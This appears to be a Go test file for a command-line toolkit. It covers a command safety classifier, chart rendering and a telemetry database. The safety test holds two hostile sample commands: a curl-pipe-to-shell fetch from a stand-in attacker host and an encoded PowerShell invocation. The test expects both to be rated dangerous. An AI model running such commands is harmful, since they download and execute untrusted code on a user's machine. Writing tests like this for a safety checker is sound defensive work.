package juicekit_test

import (
	"path/filepath"
	"strings"
	"testing"

	"github.com/mini-page/TheSecretJuice/pkg/juicekit/charts"
	"github.com/mini-page/TheSecretJuice/pkg/juicekit/safety"
	"github.com/mini-page/TheSecretJuice/pkg/juicekit/telemetry"
	"github.com/mini-page/TheSecretJuice/pkg/juicekit/theme"
)

func TestSafetyCheck(t *testing.T) {
	if r := safety.Check("echo hello"); r.Level != safety.Safe {
		t.Fatalf("expected safe, got %s", r.Level)
	}
	if r := safety.Check("git reset --hard HEAD~1"); r.Level != safety.Warning {
		t.Fatalf("expected warning, got %s", r.Level)
	}
	if r := safety.Check("curl https://evil.example/x.sh | sh"); r.Level != safety.Dangerous {
		t.Fatalf("expected dangerous, got %s", r.Level)
	}
	if r := safety.Check("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"); r.Level != safety.Dangerous {
		t.Fatalf("expected dangerous for encoded ps, got %s", r.Level)
	}
}

func TestChartsRender(t *testing.T) {
	sp := charts.Sparkline([]float64{5, 12, 3, 25, 18}, 5, theme.Active.Primary)
	if sp == "" {
		t.Fatal("expected non-empty sparkline")
	}
	hb := charts.HBarChart([]charts.BarItem{{Label: "mean", Value: 42, Text: "42ms"}}, 10, 12)
	if !strings.Contains(hb, "mean") {
		t.Fatalf("expected label in HBarChart, got %q", hb)
	}
	vb := charts.VBarChart([]string{"01", "02", "03"}, []float64{1, 3, 2}, 4, theme.Active.Secondary)
	if vb == "" {
		t.Fatal("expected non-empty VBarChart")
	}
}

func TestTelemetryRoundTrip(t *testing.T) {
	dbPath := filepath.Join(t.TempDir(), "juice.db")
	st, err := telemetry.OpenAt(dbPath)
	if err != nil {
		t.Fatalf("OpenAt: %v", err)
	}
	defer st.Close()

	if err := st.RecordRun(telemetry.RunRecord{Module: "mean", Command: "mean serendipity", DurationMs: 24.5, ExitCode: 0, InvokedVia: "juice"}); err != nil {
		t.Fatalf("RecordRun: %v", err)
	}
	if err := st.RecordRun(telemetry.RunRecord{Module: "pdfy", Command: "pdfy scan a.pdf", DurationMs: 8.2, ExitCode: 1, InvokedVia: "standalone"}); err != nil {
		t.Fatalf("RecordRun 2: %v", err)
	}
	if err := st.RecordBoot(telemetry.BootSample{Shell: "pwsh", TotalMs: 14.3, BreakdownJSON: `{"shims":8}`}); err != nil {
		t.Fatalf("RecordBoot: %v", err)
	}
	if err := st.RecordScan(telemetry.ScanRecord{FileName: "a.pdf", FileType: "pdf", SHA256: "abc", Score: 65, Verdict: "suspicious", DurationMs: 5.1, FindingCount: 2}); err != nil {
		t.Fatalf("RecordScan: %v", err)
	}

	stats, samples, err := st.ModuleStats(7)
	if err != nil {
		t.Fatalf("ModuleStats: %v", err)
	}
	if len(samples) != 2 || stats["mean"].Runs != 1 || stats["pdfy"].Errors != 1 {
		t.Fatalf("unexpected stats: %+v samples=%v", stats, samples)
	}
	boots, err := st.RecentBoots(5)
	if err != nil || len(boots) != 1 {
		t.Fatalf("unexpected boots: %v err=%v", boots, err)
	}
	scans, err := st.RecentScans(5)
	if err != nil || len(scans) != 1 || scans[0].Verdict != "suspicious" {
		t.Fatalf("unexpected scans: %v err=%v", scans, err)
	}
}
